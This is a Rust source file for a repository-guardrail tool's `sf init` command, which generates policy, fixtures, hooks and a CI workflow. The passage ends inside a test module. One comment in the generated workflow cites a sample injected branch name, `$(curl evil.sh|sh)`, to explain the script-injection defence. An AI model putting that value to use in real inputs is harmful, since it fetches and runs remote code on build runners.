//! `sf init` — write the enforcement into the target repository.
//!
//! This is the part that matters for adoption: the tool does not ask a team to
//! hand-write policy, fixtures and CI. It generates them, seeds the ratchet
//! from what the repository looks like today, and leaves a diff a reviewer can
//! read.

use crate::catalog::{Catalog, Layer, RatchetPolicy};
use crate::checks::{self, Ctx, options_for};
use crate::clock;
use crate::fixtures;
use crate::policy::{FIXTURES_DIR, POLICY_PATH, Policy, RULES_DIR};
use crate::ratchet::Ratchet;
use crate::scan;
use anyhow::{Result, bail};
use std::collections::{BTreeMap, BTreeSet};
use std::path::{Path, PathBuf};

pub struct InitOptions {
    pub name: String,
    pub languages: Vec<String>,
    pub layers: Vec<String>,
    pub force: bool,
    /// What an interview decided, if one was run. Without it `init` scaffolds
    /// the default layers and nothing is tailored to this repository.
    pub plan: Option<crate::interview::Plan>,
    pub answers: Option<crate::interview::Answers>,
    /// Where to write the rule reference, for repositories that already have
    /// a documentation convention of their own.
    pub rules_document: Option<String>,
}

pub fn run(root: &Path, catalog: &Catalog, opts: &InitOptions) -> Result<Vec<String>> {
    let policy_path = root.join(POLICY_PATH);
    if policy_path.exists() && !opts.force {
        bail!(
            "{} already exists — pass --force to overwrite",
            policy_path.display()
        );
    }

    // The interview can pull a rule in from a layer that was not selected —
    // saying "we use repositories" enables the L0 rule even on a day-one
    // L1/L4/L5 install, because the person just said the boundary is real.
    let selected = select_rules(catalog, opts, root);
    if selected.is_empty() {
        bail!("no rules match the requested layers");
    }

    let template_rules = interview_rules(opts)?;
    let mut written = Vec::new();
    write(
        root,
        POLICY_PATH,
        &policy_document(opts, &selected, root, &template_rules),
        &mut written,
    )?;
    write(
        root,
        opts.rules_document.as_deref().unwrap_or("docs/rules.md"),
        &rules_document(opts, &selected, &template_rules),
        &mut written,
    )?;
    if let Some(answers) = &opts.answers {
        write_from_interview(root, answers, &template_rules, &mut written)?;
    }
    write_cadence_files(root, &selected, &mut written)?;
    write_if_absent(
        root,
        ".github/workflows/software-factory.yml",
        &workflow(&opts.languages, &selected),
        &mut written,
    )?;
    write_automation(root, &mut written)?;
    write_fixtures(root, &selected, &mut written)?;
    write_root_allowlist(root, &selected, &mut written)?;
    Ok(written)
}

/// Instantiate the templates the interview asked for, once. The policy has to
/// enable each one and each fixture has to carry it, so both are computed from
/// the same list — and a template that fails to fill in aborts the whole init
/// before anything is written.
fn interview_rules(opts: &InitOptions) -> Result<Vec<(String, crate::interview::Instantiated)>> {
    let Some(plan) = &opts.plan else {
        return Ok(Vec::new());
    };
    plan.templates
        .iter()
        .map(|name| {
            Ok((
                name.clone(),
                crate::interview::instantiate(name, &plan.vars)?,
            ))
        })
        .collect()
}

/// Rules the interview asked for that are not in the catalog: templates with
/// this repository's own names filled in, each with the fixture that proves it
/// fires, plus the record of who decided what.
fn write_from_interview(
    root: &Path,
    answers: &crate::interview::Answers,
    template_rules: &[(String, crate::interview::Instantiated)],
    written: &mut Vec<String>,
) -> Result<()> {
    for (name, built) in template_rules {
        write(
            root,
            &format!("{RULES_DIR}/{name}.yaml"),
            &built.body,
            written,
        )?;
        let base = format!("{FIXTURES_DIR}/{}", built.rule.id);
        write(
            root,
            &format!("{base}/{POLICY_PATH}"),
            &fixtures::minimal_policy(&built.rule.id),
            written,
        )?;
        // The fixture runs under a builtin-only catalog extended by its own
        // rules dir (verify::run_fixture, `let _ = catalog`). A template rule
        // is not builtin, so without its yaml here the fixture has nothing to
        // trip and the mutation proves nothing — the rule would read as
        // verified while being untested. Copy it beside the policy that
        // enables it.
        write(
            root,
            &format!("{base}/{RULES_DIR}/{name}.yaml"),
            &built.body,
            written,
        )?;
        for (path, body) in &built.fixture {
            write(root, &format!("{base}/{path}"), body, written)?;
        }
    }
    write(
        root,
        "docs/architecture-decisions.md",
        &decision_record(answers)?,
        written,
    )?;
    Ok(())
}

/// What was decided, in the words of the interview, next to the rules it
/// produced. A rule whose reason is only in someone's memory is a rule that
/// gets deleted the first time it is inconvenient.
fn decision_record(answers: &crate::interview::Answers) -> Result<String> {
    let interview = crate::interview::Interview::load()?;
    let mut out = String::from(
        "# Architecture decisions\n\n\
         Answers from the `factory-init` interview, and the rules each one\n\
         produced. Change an answer here and re-run `sf init --answers` rather\n\
         than editing the generated policy by hand: the answer is the decision,\n\
         the policy is its consequence.\n",
    );
    for (id, answer) in &answers.answers {
        let Some(decision) = interview.get(id) else {
            continue;
        };
        let chosen = decision
            .options
            .iter()
            .find(|o| o.id == *answer)
            .map(|o| o.label.clone())
            .unwrap_or_else(|| answer.clone());
        out.push_str(&format!(
            "\n## {}\n\n**{}**\n\n{}\n",
            decision.question, chosen, decision.why
        ));
        if let Some(note) = decision
            .options
            .iter()
            .find(|o| o.id == *answer)
            .and_then(|o| o.note.clone())
        {
            out.push_str(&format!("\n{note}\n"));
        }
    }
    Ok(out)
}

/// The files L4 rules need in order to be about anything.
fn write_cadence_files(
    root: &Path,
    selected: &[&crate::catalog::Rule],
    written: &mut Vec<String>,
) -> Result<()> {
    if selected
        .iter()
        .any(|r| r.id == "L4.PLAN_DECLARES_EXIT_CONDITION")
    {
        write_if_absent(root, "plans/next-steps.md", NEXT_STEPS, written)?;
    }
    Ok(())
}

/// Seeded last, because most of what lands at the root is this command's own
/// scaffolding: the workflow, the hook, the plans directory, the fixtures.
/// Written before they exist, the allowlist omits them and the first
/// `sf check` after `sf init` fails on files `sf init` wrote.
fn write_root_allowlist(
    root: &Path,
    selected: &[&crate::catalog::Rule],
    written: &mut Vec<String>,
) -> Result<()> {
    if selected
        .iter()
        .any(|r| r.id == "L4.ROOT_FILES_ARE_DECLARED")
    {
        write_if_absent(root, ".allowed-root-files", &root_allowlist(root)?, written)?;
    }
    Ok(())
}

fn write_automation(root: &Path, written: &mut Vec<String>) -> Result<()> {
    if !write_if_absent(root, ".githooks/pre-commit", PRE_COMMIT, written)? {
        println!("      add these two lines to it:  sf verify  /  sf check");
        return Ok(());
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let hook = root.join(".githooks/pre-commit");
        std::fs::set_permissions(&hook, std::fs::Permissions::from_mode(0o755))?;
    }
    Ok(())
}

fn write_fixtures(
    root: &Path,
    selected: &[&crate::catalog::Rule],
    written: &mut Vec<String>,
) -> Result<()> {
    let mut skipped: Vec<&str> = Vec::new();
    for rule in selected {
        let Some(fixture) = fixtures::for_rule(&rule.id) else {
            skipped.push(&rule.id);
            continue;
        };
        let base = format!("{FIXTURES_DIR}/{}", rule.id);
        write(
            root,
            &format!("{base}/{POLICY_PATH}"),
            &fixtures::fixture_policy(fixture),
            written,
        )?;
        for (path, body) in fixture.files {
            write(root, &format!("{base}/{path}"), body, written)?;
        }
        if let Some(repair) = fixtures::repair_for(&rule.id) {
            let overlays: BTreeMap<&str, &str> = repair.iter().copied().collect();
            let body = serde_json::to_string_pretty(&overlays)?;
            write(
                root,
                &format!("{base}/{}", fixtures::REPAIR_FILE),
                &format!("{body}\n"),
                written,
            )?;
        }
    }
    for rule_id in skipped {
        println!(
            "note: {rule_id} has no built-in fixture; add one by hand at {FIXTURES_DIR}/{rule_id}/"
        );
    }
    Ok(())
}

/// Rules to switch on: the requested layers, plus anything an interview
/// answer justified, minus anything an answer ruled out. Saying "we use
/// repositories" turns the L0 rule on even on a day-one L1/L4/L5 install,
/// because the person just told you the boundary is real.
fn select_rules<'a>(
    catalog: &'a Catalog,
    opts: &InitOptions,
    root: &Path,
) -> Vec<&'a crate::catalog::Rule> {
    let enabled: Vec<String> = opts
        .plan
        .as_ref()
        .map(|p| p.enable.iter().cloned().collect())
        .unwrap_or_default();
    let disabled: Vec<String> = opts
        .plan
        .as_ref()
        .map(|p| p.disable.iter().cloned().collect())
        .unwrap_or_default();
    catalog
        .rules
        .values()
        .filter(|r| {
            (opts.layers.iter().any(|l| l == r.layer.as_str()) || enabled.contains(&r.id))
                && !disabled.contains(&r.id)
                // `plans/next-steps.md` is deliberately an index rather than a
                // plan and the rule excludes it. Enabling the proof budget in
                // a fresh repository would therefore make the rule inert on
                // day one, which is the exact state L5 refuses.
                && (r.id != "L4.PLAN_PROOF_BUDGET" || has_scoped_plan(root))
                // Same argument for the runtime preflight: a root that pins
                // no version gives it nothing to hold a process to.
                && (!matches!(r.check, crate::catalog::CheckKind::RuntimePin)
                    || crate::checks::runtime_pin::inert_reason(root).is_none())
                // The CI budget rule is opt-in per repository: init cannot
                // invent ceilings, so enabling it here would make it inert.
                && !matches!(r.check, crate::catalog::CheckKind::CiBudget)
        })
        .collect()
}

/// A plan the proof-budget rule can actually measure. The execution-order
/// index is intentionally excluded by that rule, so it cannot justify turning
/// the rule on during a fresh install.
fn has_scoped_plan(root: &Path) -> bool {
    std::fs::read_dir(root.join("plans"))
        .ok()
        .into_iter()
        .flatten()
        .filter_map(|entry| entry.ok())
        .any(|entry| {
            entry.file_type().is_ok_and(|kind| kind.is_file())
                && entry.path().extension().is_some_and(|ext| ext == "md")
                && entry.file_name() != "next-steps.md"
        })
}

/// For files a repository may already own: hooks, workflows, allowlists, the
/// execution order. `init` writes what is missing and never replaces what is
/// there. Overwriting one of these deletes checks the repository was already
/// running, or a curated list somebody wrote reasons into — destructive in a
/// way `--force` was never meant to authorise.
fn write_if_absent(root: &Path, rel: &str, body: &str, written: &mut Vec<String>) -> Result<bool> {
    if root.join(rel).exists() {
        println!("note: {rel} already exists and was left alone");
        return Ok(false);
    }
    write(root, rel, body, written)?;
    Ok(true)
}

fn write(root: &Path, rel: &str, body: &str, written: &mut Vec<String>) -> Result<()> {
    let path = root.join(rel);
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    std::fs::write(&path, body)?;
    written.push(rel.to_string());
    Ok(())
}

/// Write the mutation fixtures for every rule, without touching the policy.
/// Adding a rule should not mean re-scaffolding the repository.
///
/// The selection is every rule with a built-in fixture, not merely the enabled
/// ones. A rule switched off with a written decision is pointed at nothing
/// here *because* its fixture lives in some other vocabulary, and the rules
/// document's "proven by their fixtures, simply pointed at nothing here" rests
/// on those trees existing — see the method doc for the full argument.
pub fn refresh_fixtures(root: &Path, catalog: &Catalog) -> Result<Vec<String>> {
    let selected: Vec<&crate::catalog::Rule> = catalog
        .rules
        .values()
        .filter(|r| fixtures::for_rule(&r.id).is_some())
        .collect();
    let mut written = Vec::new();
    write_fixtures(root, &selected, &mut written)?;
    Ok(written)
}

/// Freeze today's violations so the rules can be adopted by a repository that
/// already breaks them. New violations still fail from the first run.
pub fn seed_ratchet(root: &Path, catalog: &Catalog, months: i64) -> Result<(Ratchet, usize)> {
    // The ratchet on disk is the only record of when this debt was accepted.
    // Re-seeding recomputes the frozen keys, never the deadline.
    let previous = Ratchet::load(root)?;
    let policy = Policy::load(root)?;
    let files = scan::walk(root, &policy)?;
    let empty = Ratchet::default();
    let ctx = Ctx {
        root,
        policy: &policy,
        catalog,
        files: &files,
        ratchet: &empty,
        changed: None,
        base: None,
        today: clock::today(),
        allow_commands: false,
        overlay: None,
    };
    let review_by = clock::plus_months(&ctx.today, months);
    let mut ratchet = Ratchet::default();
    let mut total = 0;
    for (instance, base) in policy.instances() {
        let Some(rule) = catalog.get(&base) else {
            continue;
        };
        if rule.ratchet == RatchetPolicy::None {
            continue;
        }
        let rule = &checks::as_instance(rule, &instance);
        let (id, _) = (&instance, ());
        let keys: BTreeSet<String> = checks::run_one(rule, &ctx)?
            .into_iter()
            .map(|f| f.key)
            .collect();
        total += keys.len();
        ratchet.seed(id, keys, &review_by, previous.rules.get(id.as_str()));
    }
    ratchet.save(root)?;
    Ok((ratchet, total))
}

/// Write the locks for every enabled lock rule that declares a scope.
pub fn update_locks(root: &Path, catalog: &Catalog) -> Result<Vec<String>> {
    let policy = Policy::load(root)?;
    let files = scan::walk(root, &policy)?;
    let ratchet = Ratchet::default();
    let ctx = Ctx {
        root,
        policy: &policy,
        catalog,
        files: &files,
        ratchet: &ratchet,
        changed: None,
        base: None,
        today: clock::today(),
        allow_commands: false,
        overlay: None,
    };
    let mut written = Vec::new();
    for (instance, base) in policy.instances() {
        let Some(rule) = catalog.get(&base) else {
            continue;
        };
        if !matches!(rule.check, crate::catalog::CheckKind::Lock) {
            continue;
        }
        let rule = &checks::as_instance(rule, &instance);
        let opts = options_for(rule, &policy)?;
        if opts.scope.is_empty() {
            continue;
        }
        let Some(lock_file) = opts.lock_file.clone() else {
            continue;
        };
        let lock = checks::lock::current(&opts, &ctx)?;
        lock.save(&root.join(&lock_file))?;
        written.push(lock_file);
    }
    // Not scope-driven like the lock rules above: it records every enabled
    // rule's reach so the next binary can be compared against it, and is
    // written only when the rule that reads it is on. A repository that did
    // not adopt that rule should not find a file it never asked for —
    // `L4.ROOT_FILES_ARE_DECLARED` already taught this command that
    // scaffolding nobody asked for is scaffolding that goes red.
    if policy.any_instance_enabled("L2.CATALOG_ONLY_TIGHTENS") {
        written.push(crate::fingerprint::CatalogLock::of(catalog, &policy).write(root)?);
    }
    Ok(written)
}

/// Dependency manifests that actually exist here. A lock over files that are
/// not present is the same as no lock at all.
fn dependency_manifests(root: &Path) -> Vec<String> {
    [
        "package.json",
        "pyproject.toml",
        "requirements.txt",
        "go.mod",
        "Cargo.toml",
        "Cargo.lock",
        "Gemfile",
    ]
    .iter()
    .filter(|name| root.join(name).exists())
    .map(|name| name.to_string())
    .collect()
}

fn interview_options(opts: &InitOptions, rule_id: &str) -> Option<String> {
    let value = opts.plan.as_ref()?.options.get(rule_id)?;
    let rendered = serde_yaml::to_string(value).ok()?;
    let indented: String = rendered
        .lines()
        .map(|line| format!("      {line}\n"))
        .collect();
    Some(format!("    options:\n{indented}"))
}

fn policy_document(
    opts: &InitOptions,
    selected: &[&crate::catalog::Rule],
    root: &Path,
    template_rules: &[(String, crate::interview::Instantiated)],
) -> String {
    let mut out = String::new();
    out.push_str(
        "# Which rules this repository enforces, and how its paths map onto the\n\
         # catalog's neutral vocabulary. `sf explain <RULE>` prints the reasoning\n\
         # behind any rule below.\n\
         version: 1\n\
         project:\n",
    );
    out.push_str(&format!("  name: {}\n", opts.name));
    out.push_str(&format!("  languages: [{}]\n", opts.languages.join(", ")));
    out.push_str("  exclude: []\n\ndocs:\n  scan:\n    - \"docs/**/*.md\"\n    - \"*.md\"\n");
    if let Some(path) = &opts.rules_document {
        out.push_str(&format!("  rules_document: \"{path}\"\n"));
    }
    out.push('\n');
    out.push_str(
        "# A gate activates from the paths a change touches, never from a label\n\
         # or a sentence in a pull request. See L3.GATE_HAS_FRESH_EVIDENCE.\n\
         gates: {}\n\nrules:\n",
    );
    for rule in selected {
        out.push_str(&format!("  # {} — {}\n", rule.layer.as_str(), rule.title));
        out.push_str(&format!("  {}:\n    enabled: true\n", rule.id));
        if let Some(block) = interview_options(opts, &rule.id) {
            out.push_str(&block);
            continue;
        }
        // The guardrail's own lock ships with the right scope; the others
        // cannot be guessed, so they are filled from what is actually here.
        if rule.id == "L2.DEPENDENCIES_CHANGE_DELIBERATELY" {
            let manifests = dependency_manifests(root);
            out.push_str("    options:\n      scope:\n");
            for manifest in &manifests {
                out.push_str(&format!("        - \"{manifest}\"\n"));
            }
            if manifests.is_empty() {
                out.push_str(
                    "        # No dependency manifest found. Add yours, or disable the rule.\n",
                );
            }
        } else if rule.id == "L2.GENERATED_FILES_ARE_LOCKED" {
            out.push_str(
                "    options:\n      # Nothing is locked until you say what is generated. An enabled\n      \
                 # lock with an empty scope is inert, and L5.NO_INERT_RULE will say so.\n      scope: []\n",
            );
        }
    }
    out.push_str(&template_rule_entries(opts, template_rules));
    out
}

/// The policy lines that switch on the template rules an interview
/// instantiated. They are not in the builtin catalog, so the main loop in
/// `policy_document` never sees them; enabling them here is what makes the
/// interview's promise real instead of a rule that only reads well in
/// docs/rules.md. Each rule's config rides in the template's own `defaults`.
fn template_rule_entries(
    opts: &InitOptions,
    template_rules: &[(String, crate::interview::Instantiated)],
) -> String {
    let mut out = String::new();
    for (_, built) in template_rules {
        let rule = &built.rule;
        out.push_str(&format!("  # {} — {}\n", rule.layer.as_str(), rule.title));
        out.push_str(&format!("  {}:\n    enabled: true\n", rule.id));
        if let Some(block) = interview_options(opts, &rule.id) {
            out.push_str(&block);
        }
    }
    out
}

/// Regenerate the rule sections, preserving whatever a human wrote above them.
/// Everything before the first `## L` heading is this repository's own
/// reasoning and is never touched.
pub fn refresh_rules_document(root: &Path, catalog: &Catalog) -> Result<()> {
    let (path, out) = rules_document_content(root, catalog)?;
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent)?;
    }
    std::fs::write(path, out)?;
    Ok(())
}

pub fn rules_document_content(root: &Path, catalog: &Catalog) -> Result<(PathBuf, String)> {
    let policy = Policy::load(root)?;
    let selected: Vec<&crate::catalog::Rule> = catalog
        .rules
        .values()
        .filter(|r| policy.any_instance_enabled(&r.id))
        .collect();
    let path = root.join(policy.docs.rules_document());
    let existing = std::fs::read_to_string(&path).unwrap_or_default();
    let preamble: String = existing
        .lines()
        .take_while(|line| !line.starts_with("## L"))
        .collect::<Vec<_>>()
        .join("\n");
    let mut out = if preamble.trim().is_empty() {
        rules_preamble(&policy.project.name)
    } else {
        preamble.trim_end().to_string()
    };
    out.push('\n');
    out.push_str(&rule_sections(&selected));
    Ok((path, out))
}

fn rules_preamble(name: &str) -> String {
    format!(
        "# Rules {} enforces\n\n\
         Generated by `sf init`. Every rule below is enforced in CI; this document\n\
         is the other half of the pair — the half that says why. Replace the\n\
         generic reasoning with this repository's own decision as it acquires one,\n\
         but do not delete a rule's section while the rule is enabled:\n\
         `L4.EVERY_RULE_HAS_A_WHY` fails when enforcement and prose come apart.\n",
        name
    )
}

fn rules_document(
    opts: &InitOptions,
    selected: &[&crate::catalog::Rule],
    template_rules: &[(String, crate::interview::Instantiated)],
) -> String {
    let mut all: Vec<&crate::catalog::Rule> = selected.to_vec();
    all.extend(template_rules.iter().map(|(_, built)| &built.rule));
    all.sort_by(|a, b| a.id.cmp(&b.id));
    format!("{}\n{}", rules_preamble(&opts.name), rule_sections(&all))
}

fn rule_sections(selected: &[&crate::catalog::Rule]) -> String {
    let mut out = String::new();
    let mut layer = None;
    for rule in selected {
        if layer != Some(rule.layer) {
            layer = Some(rule.layer);
            out.push_str(&format!(
                "\n## {} — {}\n",
                rule.layer.as_str(),
                layer_title(rule.layer)
            ));
        }
        out.push_str(&format!(
            "\n### {}\n\n**{}**\n\n{}\n\n**Why.** {}\n\n**Fix.** {}\n",
            rule.id, rule.title, rule.statement, rule.why, rule.fix
        ));
    }
    out
}

pub fn layer_title(layer: Layer) -> &'static str {
    match layer {
        Layer::L0 => "Shape: where things live",
        Layer::L1 => "Grain: how the code reads",
        Layer::L2 => "Contract: no drift from the source of truth",
        Layer::L3 => "Effect: a real actor achieved the outcome",
        Layer::L4 => "Cadence: docs, plans and rules stay attached",
        Layer::L5 => "Meta: the guardrail is proven to fire",
        Layer::L6 => "Hazard: the defect classes this repository hunts",
    }
}

fn root_allowlist(root: &Path) -> Result<String> {
    // Seeded from what git would actually carry. Reading the directory
    // directly puts .DS_Store and editor droppings into a permission gate,
    // which is the opposite of what the gate is for.
    let policy = Policy {
        version: 1,
        project: crate::policy::Project {
            name: String::new(),
            languages: Vec::new(),
            exclude: Vec::new(),
            roots: Vec::new(),
            default_branch: None,
        },
        rules: Default::default(),
        gates: Default::default(),
        docs: Default::default(),
    };
    // Collapsed to the first path segment, which is what
    // `L4.ROOT_FILES_ARE_DECLARED` counts: a root directory is a root entry
    // there, so a seeder that emitted only loose files disagreed with the
    // check it was seeding and every fresh install began red.
    let names: BTreeSet<String> = scan::walk(root, &policy)?
        .into_iter()
        .map(|f| match f.rel.split_once('/') {
            Some((first, _)) => first.to_string(),
            None => f.rel,
        })
        .collect();
    Ok(format!(
        "# Files allowed at the repository root. Adding a line here is the\n\
         # deliberate act; NOTES.md appearing without one is the reflex.\n{}\n",
        names.into_iter().collect::<Vec<_>>().join("\n")
    ))
}

/// Every adopter hits this: the fixtures are broken on purpose, and the
/// repository's own linter, type checker or test collector will find them.
pub const FIXTURES_HINT: &str = "\
.software-factory/mutations holds deliberately broken repositories — one per\n      \
rule, each violating exactly that rule. Exclude it from your linter, type\n      \
checker and test collector, or they will report the fixtures as defects:\n      \
  ruff       extend-exclude = [\".software-factory/mutations\"]\n      \
  eslint     ignores: [\".software-factory/mutations/**\"]\n      \
  pytest     norecursedirs = .software-factory\n      \
  mypy       exclude = .software-factory/mutations\n      \
  bandit     exclude_dirs = [\".software-factory\"] in [tool.bandit]\n      \
  zizmor     scan .github/workflows/ rather than the repository root\n      \
  rubocop    AllCops: Exclude: ['.software-factory/mutations/**/*'] in .rubocop.yml\n      \
  standardrb ignore: ['.software-factory/mutations/**/*'] in .standard.yml\n      \
  rspec      --exclude-pattern '.software-factory/**/*_spec.rb'\n      \
  brakeman   --skip-files .software-factory/";

const NEXT_STEPS: &str = "# Next steps\n\n\
The execution order. One table, short on purpose: this is the file to reread\n\
weekly, and the file an agent reads to know what is next.\n\n\
A plan not listed here is written, valid, and off the critical path until its\n\
precondition exists. Park it in the second table rather than deleting it.\n\n\
| # | Work | Exit condition |\n| --- | --- | --- |\n| 1 | _first plan_ | _the externally visible effect that ends it_ |\n\n\
## Parked\n\n| Work | Waiting on |\n| --- | --- |\n";

/// The workflow, with the hazard tooling wired in for the languages this
/// repository actually uses. Tools that need a toolchain the runner does not
/// have by default — thread sanitizers, benchmark baselines — are deliberately
/// left out: their rules will fire, get a review date, and become a decision
/// somebody made rather than a step nobody reads.
fn workflow(languages: &[String], selected: &[&crate::catalog::Rule]) -> String {
    let mut out = String::from(
        "name: software factory\n\n\
         on:\n  pull_request:\n  push:\n    branches: [main]\n\n\
         permissions:\n  contents: read\n\n\
         jobs:\n  factory:\n    runs-on: ubuntu-latest\n    steps:\n      \
         # Actions are pinned by commit SHA, never by tag: a tag is a mutable\n      \
         # pointer the action's owner can move under you, and a SHA is the only\n      \
         # immutable release GitHub offers. The trailing comment is the version,\n      \
         # because a bare SHA tells a reader nothing and gives a bump nothing to\n      \
         # aim at.\n      \
         - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        \
         with:\n          fetch-depth: 0\n          \
         # this job never pushes, so the checkout token has no reason to stay\n          \
         # behind in .git/config where a later step can read it back out\n          \
         persist-credentials: false\n      \
         # Pinned to a tag, not to the tip of main. The catalog ships inside\n      \
         # the binary, so tracking main means an upstream commit can change\n      \
         # what an enabled rule matches and turn this build red with nothing\n      \
         # in this repository having moved. Bump this deliberately, then run\n      \
         # `sf lock`: L2.CATALOG_ONLY_TIGHTENS reports every enabled rule the\n      \
         # upgrade made weaker.\n      \
         - name: Install sf\n        run: cargo install --git https://github.com/nicolasmelo1/software-factory --tag v@@sf_version@@ --locked\n      \
         # verify first: a check that stopped firing makes the run below\n      \
         # meaningless, and it is the cheaper failure to discover.\n      \
         - name: Prove the checks still fire\n        run: sf verify\n      \
         # base_ref is the pull request author's branch name, and on a fork they\n      \
         # choose it. Interpolated straight into `run:` that is script injection:\n      \
         # the ${{ }} is substituted into the script before any shell sees it, so\n      \
         # a branch named `$(curl evil.sh|sh)` executes as the runner. Through\n      \
         # `env:` the value arrives as a variable the shell expands but never\n      \
         # re-parses.\n      \
         - name: Check the repository\n        env:\n          \
         BASE_REF: ${{ github.base_ref || 'main' }}\n        \
         run: sf check --changed \"origin/$BASE_REF\"\n",
    );
    if !selected
        .iter()
        .any(|r| r.layer == crate::catalog::Layer::L6)
    {
        return pinned(out);
    }
    // fetch-depth: 0 because the secret scanner diffs against the base
    // commit on a pull request, and a shallow clone leaves it nothing to
    // diff against — it then fails with an empty result and no explanation.
    out.push_str(
        "\n  hazards:\n    runs-on: ubuntu-latest\n    steps:\n      \
         - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        \
         with:\n          fetch-depth: 0\n          persist-credentials: false\n",
    );
    out.push_str(
        // gitleaks-action refuses to scan a pull request without a token, and
        // says so only at run time. Passing the automatic one is the whole fix.
        // The token is required to scan a pull request at all; the two
        // flags stop the action reaching for permissions the job does not
        // grant, which it does by posting a comment and then failing 403.
        "      - name: Committed secrets\n        \
         uses: gitleaks/gitleaks-action@ff98106e4c7b2bc287b24eaf42907196329070c7 # v2.3.9\n        \
         env:\n          GITHUB_TOKEN: ${{ secrets.GITHUB_TOKEN }}\n          \
         GITLEAKS_ENABLE_COMMENTS: \"false\"\n          \
         GITLEAKS_ENABLE_SUMMARY: \"false\"\n",
    );
    // The workflow scanner is language-neutral — it reads this file, not the
    // application — so it goes here rather than in `hazard_steps`.
    out.push_str(
        "      # The workflows are code too, and they are the code holding the\n      \
         # tokens. Nothing else in this job reads them. actionlint is not the\n      \
         # tool for this: it validates syntax and expressions, not injection.\n      \
         - name: Insecure workflows\n        \
         uses: zizmorcore/zizmor-action@3dc1ecc9bcb9e94e9b2c709687979e1298497054 # v0.6.2\n        \
         with:\n          \
         # Point it at the real workflows only. Left to walk the repository it\n          \
         # also audits .software-factory/mutations, whose workflows are broken\n          \
         # on purpose — every finding there is a fixture doing its job.\n          \
         inputs: .github/workflows/\n          \
         # the SARIF upload wants security-events: write, which this job does\n          \
         # not grant. Annotations put each finding on the diff instead, and\n          \
         # zizmor still exits non-zero, which is what fails the build.\n          \
         advanced-security: false\n          annotations: true\n",
    );
    for language in languages {
        out.push_str(hazard_steps(language));
    }
    pinned(out)
}

/// The generated workflow installs the `sf` that generated it, by tag.
///
/// Substituted rather than written into the literal because the literal also
/// carries `${{ ... }}` expressions GitHub has to see intact, so `format!` is
/// not available here. `@@name@@` is the placeholder form this repository
/// already uses for the parameterised rules in `templates/`.
fn pinned(workflow: String) -> String {
    workflow.replace("@@sf_version@@", env!("CARGO_PKG_VERSION"))
}

/// Each scanner is told to skip the mutation fixtures. Those are deliberately
/// broken repositories — a request with no timeout, an undefined name, a
/// banned `Any` — so every scanner finds them, and every one of those findings
/// is the fixture doing its job.
fn hazard_steps(language: &str) -> &'static str {
    match language {
        "python" => concat!(
            "      - uses: actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065 # v5.6.0\n        with:\n          python-version: '3.12'\n",
            "      - run: pip install pip-audit bandit vulture\n",
            "      - name: Dependency vulnerabilities\n        run: pip-audit\n",
            "      - name: Insecure patterns\n        run: bandit -r . --exclude ./.software-factory,./.venv,./node_modules,./tests\n",
            "      - name: Dead code\n        run: vulture . --exclude .software-factory\n",
        ),
        "typescript" => concat!(
            "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020 # v4.4.0\n        with:\n          node-version: '22'\n",
            "      - name: Dependency vulnerabilities\n        run: npm audit --audit-level=high\n",
            "      - name: Insecure patterns\n        run: npx --yes semgrep --config auto --error --exclude .software-factory\n",
            "      - name: Dead code\n        run: npx --yes knip\n",
        ),
        "go" => concat!(
            "      - uses: actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5.6.0\n        with:\n          go-version: stable\n",
            "      - name: Dependency vulnerabilities\n        run: go run golang.org/x/vuln/cmd/govulncheck@latest ./...\n",
            "      - name: Insecure patterns\n        run: go run github.com/securego/gosec/v2/cmd/gosec@latest -exclude-dir=.software-factory ./...\n",
            "      - name: Dead code\n        run: go run honnef.co/go/tools/cmd/staticcheck@latest ./...\n",
            "      - name: Data races\n        run: go test -race ./...\n",
        ),
        "rust" => concat!(
            // The `@cargo-audit` shorthand tag cannot be hash-pinned:
            // install-action's README warns that a pinned tool tag names a
            // commit that leaves the repository on the next release. The
            // versioned tag plus a `tool:` input is the form that pins, and it
            // pins cargo-audit's own version along with it.
            "      - name: Dependency vulnerabilities\n        \
             uses: taiki-e/install-action@a2a5f6e99e1a31540baa0468acfa302cff0f359f # v2.86.4\n        \
             with:\n          tool: cargo-audit\n",
            "      - run: cargo audit\n",
            "      - name: Insecure patterns and dead code\n        run: cargo clippy --all-targets -- -D warnings -D dead_code\n",
        ),
        "ruby" => concat!(
            "      - uses: ruby/setup-ruby@95ef2b042f9d7a56d8268cba8559e2842e2ad01b # v1.321.0\n        with:\n          ruby-version: '3.3'\n",
            "      - run: gem install bundler-audit brakeman\n",
            "      - name: Dependency vulnerabilities\n        run: bundle-audit check --update\n",
            "      - name: Insecure patterns\n        run: brakeman --no-pager --exit-on-warn --skip-files .software-factory/\n",
        ),
        _ => "",
    }
}

const PRE_COMMIT: &str = "#!/bin/sh\n\
# Enable with: git config core.hooksPath .githooks\n\
set -eu\n\n\
# verify first: a check that no longer fires would make the run below\n\
# meaningless, and it is the cheaper failure to discover.\n\
sf verify\n\
sf check\n";

/// `sf init` installs the rules and then has to survive them. Nothing else in
/// the suite runs the generator and then runs a check over its output, which
/// is how the seeder and `L4.ROOT_FILES_ARE_DECLARED` drifted apart: the check
/// learned that a root directory is a root entry, the seeder kept emitting
/// loose files only, and every fresh install failed its first `sf check` on
/// `.github`, `.githooks`, `docs` and `plans` — all four written by `sf init`.
#[cfg(test)]
mod conformance {
    use super::*;

    struct Scratch(std::path::PathBuf);

    impl Scratch {
        fn new(tag: &str) -> Scratch {
            let nanos = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .expect("clock is before the epoch")
                .as_nanos();
            let path =
                std::env::temp_dir().join(format!("sf-{tag}-{}-{nanos}", std::process::id()));
            std::fs::create_dir_all(&path).expect("scratch directory");
            Scratch(path)
        }
    }

    impl Drop for Scratch {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn findings_for(root: &Path, id: &str) -> Vec<crate::finding::Finding> {
        let catalog = Catalog::builtin().expect("builtin catalog");
        let policy = Policy::load(root).expect("generated policy loads");
        let files = scan::walk(root, &policy).expect("walk");
        let ratchet = Ratchet::default();
